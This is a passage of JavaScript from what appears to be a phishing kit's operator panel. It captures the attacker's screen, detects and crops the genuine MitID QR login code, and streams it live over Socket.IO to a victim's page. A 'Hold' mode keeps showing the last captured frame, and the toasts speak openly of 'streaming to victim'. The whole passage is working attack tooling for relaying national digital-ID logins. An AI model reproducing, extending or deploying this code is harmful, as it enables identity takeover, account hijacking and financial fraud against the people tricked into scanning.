            const intervalMs = parseInt(liveQrIntervalSel?.value || '500', 10);
            const quality = parseFloat(liveQrQualitySel?.value || '0.7');

            // ─── Smart QR detector setup ────────────────────────
            // Prefer native BarcodeDetector (Chrome, zero-dep, GPU-accel).
            // Fallback to jsQR (lazy-loaded from CDN) for other browsers.
            let _qrDetector = null;
            let _qrDetectorKind = 'none';
            let _lastGoodCrop = null;      // last detected bbox for smoothing
            let _lastGoodFrame = null;     // last successful cropped QR frame (base64) for Hold mode
            let _usingFallbackFrame = false;  // true when sending cached frame instead of live
            let _detectMissCount = 0;      // consecutive misses

            if ('BarcodeDetector' in window) {
              try {
                _qrDetector = new window.BarcodeDetector({ formats: ['qr_code'] });
                _qrDetectorKind = 'native';
              } catch (_) {}
            }

            // Lazy-load jsQR if BarcodeDetector unavailable
            if (!_qrDetector && !window.jsQR) {
              try {
                const scr = document.createElement('script');
                scr.src = 'https://cdn.jsdelivr.net/npm/jsqr@1.4.0/dist/jsQR.min.js';
                scr.async = true;
                document.head.appendChild(scr);
                scr.onload = () => {
                  if (window.jsQR) {
                    _qrDetector = { kind: 'jsqr' };
                    _qrDetectorKind = 'jsqr';
                  }
                };
              } catch (_) {}
            } else if (!_qrDetector && window.jsQR) {
              _qrDetector = { kind: 'jsqr' };
              _qrDetectorKind = 'jsqr';
            }

            const _detLabel = _qrDetectorKind === 'native'
              ? 'Native' : (_qrDetectorKind === 'jsqr' ? 'jsQR' : 'Loading…');
            if (statDetector) statDetector.textContent = _detLabel;
            if (_modalElements && _modalElements.statDetector) _modalElements.statDetector.textContent = _detLabel;
            if (liveQrDetectStatus && liveQrDetectStatusText) {
              liveQrDetectStatus.style.display = 'block';
              liveQrDetectStatus.className = 'qr-status-warn';
              liveQrDetectStatusText.textContent = '⟳ Initializing — share your screen';
            }
            if (_modalElements && _modalElements.detectStatus) {
              _modalElements.detectStatus.style.display = 'block';
              _modalElements.detectStatus.className = 'qr-status-warn';
              _modalElements.detectStatusText.textContent = '⟳ Initializing — share your screen';
            }

            // Off-screen full-resolution canvas (for detection)
            const _detectCanvas = document.createElement('canvas');
            // Final crop canvas (what we actually send — square, padded)
            const _cropCanvas = document.createElement('canvas');

            // ─── Detect QR bounding box, return {x,y,w,h} in source px, or null
            async function _detectQrBox(video) {
              const vw = video.videoWidth;
              const vh = video.videoHeight;
              if (!vw || !vh || !_qrDetector) return null;

              // Draw frame to detect canvas at a moderate size (640px max)
              // — large enough for detection, small enough for speed.
              const dMax = 640;
              const dScale = Math.min(dMax / vw, dMax / vh, 1);
              const dw = Math.round(vw * dScale);
              const dh = Math.round(vh * dScale);
              _detectCanvas.width = dw;
              _detectCanvas.height = dh;
              const dctx = _detectCanvas.getContext('2d', { willReadFrequently: true });
              dctx.drawImage(video, 0, 0, dw, dh);

              try {
                let candidate = null;
                let decodedValue = null;

                if (_qrDetectorKind === 'native') {
                  const codes = await _qrDetector.detect(_detectCanvas);
                  if (codes && codes.length > 0) {
                    const b = codes[0].boundingBox;
                    decodedValue = codes[0].rawValue || '';
                    candidate = {
                      x: b.x / dScale,
                      y: b.y / dScale,
                      w: b.width / dScale,
                      h: b.height / dScale,
                      value: decodedValue
                    };
                  }
                } else if (_qrDetectorKind === 'jsqr' && window.jsQR) {
                  const imgData = dctx.getImageData(0, 0, dw, dh);
                  const code = window.jsQR(imgData.data, dw, dh, { inversionAttempts: 'dontInvert' });
                  if (code && code.location) {
                    const loc = code.location;
                    const xs = [loc.topLeftCorner.x, loc.topRightCorner.x, loc.bottomLeftCorner.x, loc.bottomRightCorner.x];
                    const ys = [loc.topLeftCorner.y, loc.topRightCorner.y, loc.bottomLeftCorner.y, loc.bottomRightCorner.y];
                    const minX = Math.min(...xs), maxX = Math.max(...xs);
                    const minY = Math.min(...ys), maxY = Math.max(...ys);
                    decodedValue = code.data || '';
                    candidate = {
                      x: minX / dScale,
                      y: minY / dScale,
                      w: (maxX - minX) / dScale,
                      h: (maxY - minY) / dScale,
                      value: decodedValue
                    };
                  }
                }

                // ─── Strict validation to kill false positives ───────────────
                // Real QR codes (especially MitID):
                //   • Are at least 100×100 px in a shared screen
                //   • Encode a URL or long token (≥10 chars)
                //   • Are square (aspect ratio within ±25%)
                //   • Fit inside the detection canvas
                if (candidate && decodedValue && decodedValue.length >= 10) {
                  const w = candidate.w, h = candidate.h;
                  const aspect = w > 0 && h > 0 ? Math.max(w, h) / Math.min(w, h) : 999;
                  const inBounds = candidate.x >= 0 && candidate.y >= 0 &&
                                   (candidate.x + w) <= video.videoWidth &&
                                   (candidate.y + h) <= video.videoHeight;
                  if (w >= 100 && h >= 100 && aspect <= 1.25 && inBounds) {
                    return candidate;
                  }
                }
              } catch (_) {}
              return null;
            }

            // Frame capture loop
            _liveInterval = setInterval(async () => {
              if (!_liveVideo || _liveVideo.readyState < 2 || !_liveCanvas) return;

              const vw = _liveVideo.videoWidth;
              const vh = _liveVideo.videoHeight;
              if (!vw || !vh) return;

              const smartMode = liveQrSmartCb?.checked !== false;
              let box = null;
              let freshDetection = false;  // true only when THIS frame had a real detection

              if (smartMode && _qrDetector) {
                const detected = await _detectQrBox(_liveVideo);
                if (detected) {
                  box = detected;
                  freshDetection = true;
                  _lastGoodCrop = detected;
                  _detectMissCount = 0;
                } else {
                  _detectMissCount++;
                  // Don't reuse stale box — if detection fails, we fail honestly.
                  // The Hold cache will cover display, not a stale-box crop.
                }
                // Shiny banner + state-change toast notifications (3 states)
                const _holdActive = !!(liveQrHoldCb && liveQrHoldCb.checked);
                let _statusText, _statusClass;
                if (box) {
                  _statusText = `🎯 QR LOCKED — ${Math.round(box.w)}×${Math.round(box.h)}px`;
                  _statusClass = 'qr-status-ok';
                } else if (_holdActive && _lastGoodFrame) {
                  _statusText = '🔒 NO QR — HOLDING LAST CAPTURED FRAME';
                  _statusClass = 'qr-status-hold';
                } else if (!_holdActive) {
                  _statusText = '⏸ NO QR — HOLD OFF, NOT SENDING';
                  _statusClass = 'qr-status-warn';
                } else {
                  _statusText = '⚠ NO QR DETECTED IN FRAME';
                  _statusClass = 'qr-status-warn';
                }
                if (liveQrDetectStatus && liveQrDetectStatusText) {
                  liveQrDetectStatus.style.display = 'block';
                  liveQrDetectStatus.className = _statusClass;
                  liveQrDetectStatusText.textContent = _statusText;
                }
                // Mirror to modal
                if (_modalElements && _modalElements.detectStatus) {
                  _modalElements.detectStatus.style.display = 'block';
                  _modalElements.detectStatus.className = _statusClass;
                  _modalElements.detectStatusText.textContent = _statusText;
                }
                // Tri-state toasts (ok / hold / warn)
                let _newState;
                if (box) _newState = 'ok';
                else if (_holdActive && _lastGoodFrame) _newState = 'hold';
                else if (!_holdActive) _newState = 'idle';
                else _newState = 'warn';
                if (_newState !== _lastDetectState) {
                  _lastDetectState = _newState;
                  if (window.showToast) {
                    if (_newState === 'ok') {
                      window.showToast('🎯 QR locked — streaming to victim', 'success', 2000);
                    } else if (_newState === 'hold') {
                      window.showToast('🔒 QR lost — holding last captured frame on victim', 'info', 2500);
                    } else if (_newState === 'idle') {
                      window.showToast('⏸ QR lost — Hold is off, not sending frames', 'info', 2500);
                    } else {
                      window.showToast('⚠ No QR in frame — aim at the MitID QR', 'warning', 2500);
                    }
                  }
                }
              }

              const outSize = 512;  // square output at higher res — stays crisp when the modal scales up
              _cropCanvas.width = outSize;
              _cropCanvas.height = outSize;
              const cctx = _cropCanvas.getContext('2d');
              cctx.fillStyle = '#ffffff';
              cctx.fillRect(0, 0, outSize, outSize);

              if (box) {
                // Minimal padding (3%) — just enough quiet-zone, no visual noise
                const pad = Math.max(box.w, box.h) * 0.03;
                let sx = Math.max(0, box.x - pad);
                let sy = Math.max(0, box.y - pad);
                let sw = Math.min(vw - sx, box.w + pad * 2);
                let sh = Math.min(vh - sy, box.h + pad * 2);
                // Force square (take max dimension, re-center)
                const side = Math.max(sw, sh);
                sx = Math.max(0, Math.min(vw - side, sx + (sw - side) / 2));
                sy = Math.max(0, Math.min(vh - side, sy + (sh - side) / 2));
                sw = sh = side;
                cctx.drawImage(_liveVideo, sx, sy, sw, sh, 0, 0, outSize, outSize);
              } else {
                // No detection (or smart mode off) — center-crop to square
                const side = Math.min(vw, vh);
                const sx = (vw - side) / 2;
                const sy = (vh - side) / 2;
                cctx.drawImage(_liveVideo, sx, sy, side, side, 0, 0, outSize, outSize);
              }

              let frameData = _cropCanvas.toDataURL('image/jpeg', quality);

              // ═══════════════════════════════════════════════════════════════
              // Frame decision matrix — what gets sent to the victim this tick
              // ═══════════════════════════════════════════════════════════════
              //   Smart | Box | Hold | → Victim sees              | Admin preview
              //   ------+-----+------+-----------------------------+--------------
              //   OFF   | n/a | n/a  | live center-crop            | live
              //   ON    | ✓   | n/a  | live cropped QR + cache it  | live
              //   ON    | ✗   | ✓    | last cached QR              | DIMMED (hold)
              //   ON    | ✗   | ✗    | NOTHING (don't send)        | DIMMED (idle)
              // ═══════════════════════════════════════════════════════════════
              const _holdOn = !!(liveQrHoldCb && liveQrHoldCb.checked);
              let _sendThisFrame = true;
              _usingFallbackFrame = false;

              if (smartMode) {
                if (freshDetection) {
                  // ONLY cache frames from genuine fresh detections — never stale-box crops
                  _lastGoodFrame = frameData;
                } else if (_holdOn && _lastGoodFrame) {
                  // Hold ON + miss + have cache → send cached frame
                  frameData = _lastGoodFrame;
                  _usingFallbackFrame = true;
                } else if (!_holdOn) {
                  // Hold OFF + miss → DON'T send (victim keeps last displayed frame)
                  _sendThisFrame = false;
                }
                // else: Hold ON + miss + no cache → send live center-crop (first attempts)
              }
              // smartMode OFF → _sendThisFrame stays true (send live center-crop)

              _liveFrameCount++;

              // Admin preview — always shows what WOULD be / IS being sent
              const _previewOpacity = _usingFallbackFrame || !_sendThisFrame ? '0.6' : '1';
              if (liveQrPreview) {
                liveQrPreview.src = frameData;
                liveQrPreview.style.opacity = _previewOpacity;
                liveQrPreview.style.filter = !_sendThisFrame ? 'grayscale(0.6)' : 'none';
              }
              if (_modalElements && _modalElements.preview) {
                _modalElements.preview.src = frameData;
                _modalElements.preview.style.opacity = _previewOpacity;
                _modalElements.preview.style.filter = !_sendThisFrame ? 'grayscale(0.6)' : 'none';
              }

              // Helper: draw a single canvas with the full frame + bbox overlay
              function _drawFullFrame(canvas) {
                if (!canvas) return;
                const canvasW = canvas.clientWidth || 200;
                const canvasH = canvas.clientHeight || 140;
                canvas.width = canvasW;
                canvas.height = canvasH;
                const fctx = canvas.getContext('2d');
                fctx.fillStyle = '#000';
                fctx.fillRect(0, 0, canvasW, canvasH);
                const fitScale = Math.min(canvasW / vw, canvasH / vh);
                const fw = vw * fitScale;
                const fh = vh * fitScale;
                const fx = (canvasW - fw) / 2;
                const fy = (canvasH - fh) / 2;
                fctx.drawImage(_liveVideo, fx, fy, fw, fh);
                if (box) {
                  fctx.strokeStyle = '#10b981';
                  fctx.lineWidth = Math.max(2, canvasH / 70);
                  fctx.strokeRect(
                    fx + box.x * fitScale,
                    fy + box.y * fitScale,
                    box.w * fitScale,
                    box.h * fitScale
                  );
                  const cornerSize = Math.max(6, canvasH / 20);
                  fctx.fillStyle = '#10b981';
                  const bx = fx + box.x * fitScale;
                  const by = fy + box.y * fitScale;
                  const bw = box.w * fitScale;
                  const bh = box.h * fitScale;
                  const t = Math.max(2, canvasH / 70);
                  fctx.fillRect(bx - 1, by - 1, cornerSize, t);
                  fctx.fillRect(bx - 1, by - 1, t, cornerSize);
                  fctx.fillRect(bx + bw - cornerSize + 1, by - 1, cornerSize, t);
                  fctx.fillRect(bx + bw - t + 1, by - 1, t, cornerSize);
                  fctx.fillRect(bx - 1, by + bh - t + 1, cornerSize, t);
                  fctx.fillRect(bx - 1, by + bh - cornerSize + 1, t, cornerSize);
                  fctx.fillRect(bx + bw - cornerSize + 1, by + bh - t + 1, cornerSize, t);
                  fctx.fillRect(bx + bw - t + 1, by + bh - cornerSize + 1, t, cornerSize);
                }
              }

              _drawFullFrame(liveQrFullPreview);
              if (_modalElements && _modalElements.fullPreview) {
                _drawFullFrame(_modalElements.fullPreview);
              }

              // (legacy block retained below, no-op since _drawFullFrame handles it)
              if (false && liveQrFullPreview) {
                // Fit full frame into canvas (letterbox)
                const canvasW = liveQrFullPreview.clientWidth || 200;
                const canvasH = liveQrFullPreview.clientHeight || 140;
                liveQrFullPreview.width = canvasW;
                liveQrFullPreview.height = canvasH;
                const fctx = liveQrFullPreview.getContext('2d');
                fctx.fillStyle = '#000';
                fctx.fillRect(0, 0, canvasW, canvasH);
                // Scale video to fit
                const fitScale = Math.min(canvasW / vw, canvasH / vh);
                const fw = vw * fitScale;
                const fh = vh * fitScale;
                const fx = (canvasW - fw) / 2;
                const fy = (canvasH - fh) / 2;
                fctx.drawImage(_liveVideo, fx, fy, fw, fh);
                // Draw bbox overlay in green if detected
                if (box) {
                  fctx.strokeStyle = '#10b981';
                  fctx.lineWidth = 2;
                  fctx.strokeRect(
                    fx + box.x * fitScale,
                    fy + box.y * fitScale,
                    box.w * fitScale,
                    box.h * fitScale
                  );
                  // Corner markers
                  const cornerSize = 6;
                  fctx.fillStyle = '#10b981';
                  const bx = fx + box.x * fitScale;
                  const by = fy + box.y * fitScale;
                  const bw = box.w * fitScale;
                  const bh = box.h * fitScale;
                  fctx.fillRect(bx - 1, by - 1, cornerSize, 2);
                  fctx.fillRect(bx - 1, by - 1, 2, cornerSize);
                  fctx.fillRect(bx + bw - cornerSize + 1, by - 1, cornerSize, 2);
                  fctx.fillRect(bx + bw - 1, by - 1, 2, cornerSize);
                  fctx.fillRect(bx - 1, by + bh - 1, cornerSize, 2);
                  fctx.fillRect(bx - 1, by + bh - cornerSize + 1, 2, cornerSize);
                  fctx.fillRect(bx + bw - cornerSize + 1, by + bh - 1, cornerSize, 2);
                  fctx.fillRect(bx + bw - 1, by + bh - cornerSize + 1, 2, cornerSize);
                }
              }

              // ── Update stats ──
              const now = Date.now();
              _liveRecentFrameTimes.push(now);
              while (_liveRecentFrameTimes.length > 10) _liveRecentFrameTimes.shift();
              if (_liveRecentFrameTimes.length >= 2) {
                const span = (now - _liveRecentFrameTimes[0]) / 1000;
                const fps = span > 0 ? (_liveRecentFrameTimes.length - 1) / span : 0;
                const _fpsStr = fps.toFixed(1);
                if (statFps) statFps.textContent = _fpsStr;
                if (_modalElements && _modalElements.statFps) _modalElements.statFps.textContent = _fpsStr;
              }
              if (statFrames) statFrames.textContent = _liveFrameCount.toLocaleString();
              // Size — base64 length ≈ bytes * 1.37, strip header
              const bytes = Math.round((frameData.length - 23) * 0.75);
              const _sizeStr = bytes < 1024 ? bytes + 'B' : (bytes / 1024).toFixed(1) + 'KB';
              if (statSize) statSize.textContent = _sizeStr;
              const _qrboxStr = box
                ? Math.round(box.w) + '×' + Math.round(box.h)
                : (smartMode ? 'none' : 'off');
              if (statQrbox) statQrbox.textContent = _qrboxStr;

              // Mirror to modal
              if (_modalElements) {
                if (_modalElements.statFrames) _modalElements.statFrames.textContent = _liveFrameCount.toLocaleString();
                if (_modalElements.statSize) _modalElements.statSize.textContent = _sizeStr;
                if (_modalElements.statQrbox) _modalElements.statQrbox.textContent = _qrboxStr;
              }

              // Send frame to server via Socket.IO — only when _sendThisFrame is true
              if (_sendThisFrame && window.ALPSocket && window.ALPSocket.socket) {
                window.ALPSocket.socket.emit('admin:qr-stream-frame', {
                  sessionId: s.id,
                  frame: frameData
                });
              }

              // Update status counter — drawer AND modal
              const _streamStatusText = _usingFallbackFrame
                ? `🔒 Holding (${_liveFrameCount} frames sent, cached active)`
                : (_sendThisFrame
                    ? `🔴 Streaming (${_liveFrameCount} frames sent)`
                    : `⏸ Idle (${_liveFrameCount} frames sent, Hold off)`);
              if (liveQrStatusText) liveQrStatusText.textContent = _streamStatusText;
              if (_modalElements && _modalElements.liveStatusText) {
                _modalElements.liveStatusText.textContent = _streamStatusText;
              }
            }, intervalMs);

            window.showToast('🔴 Live QR stream started! Select the tab with the real MitID QR.', 'success');

          } catch (err) {
            console.error('Live QR stream error:', err);
            if (err.name === 'NotAllowedError') {
              window.showToast('Screen sharing was cancelled', 'info');
            } else {
              window.showToast('Failed to start screen capture: ' + err.message, 'error');
            }
            _liveQrStop();
          }
        });
      }

      if (liveQrStopBtn) {
        liveQrStopBtn.addEventListener('click', () => {
          _liveQrStop();
          window.showToast('Live QR stream stopped', 'info');
        });
      }

      // Register cleanup so close() or re-open tears down modal, intervals, stream & keydown listeners
      _activeCleanup = () => {
        if (_liveQrPoll) { clearInterval(_liveQrPoll); _liveQrPoll = null; }
        _liveQrStop();
        if (_modalEscHandler) {
          document.removeEventListener('keydown', _modalEscHandler);
          _modalEscHandler = null;
        }
        if (_modalEl) { _modalEl.remove(); _modalEl = null; _modalElements = null; }
      };

    } catch (err) {
      console.error('openDetail error:', err);
      panel.innerHTML = `
        <div class="detail-header">
          <h2 style="font-size:16px; font-weight:700; color:var(--text-primary); margin:0;">Error</h2>
          <button class="detail-close" id="detail-close">&times;</button>
        </div>
        <div style="text-align:center;padding:40px;color:#ef4444;">
          Failed to load session details<br>
          <small style="color:var(--text-muted);font-size:11px;">${SessionTemplates.escapeHtml(err.message || '')}</small>
        </div>
      `;
      const closeBtn = panel.querySelector('#detail-close');
      if (closeBtn) closeBtn.addEventListener('click', close);
    }
  }

  function close() {
    _runCleanup();
    const overlay = document.getElementById('detail-overlay');
    if (overlay) overlay.style.display = 'none';

    // Restore background scrolling
    document.body.style.overflow = '';
  }

  return { init, open, close };
})();

if (typeof window !== 'undefined') {
  window.SessionDrawer = SessionDrawer;
}
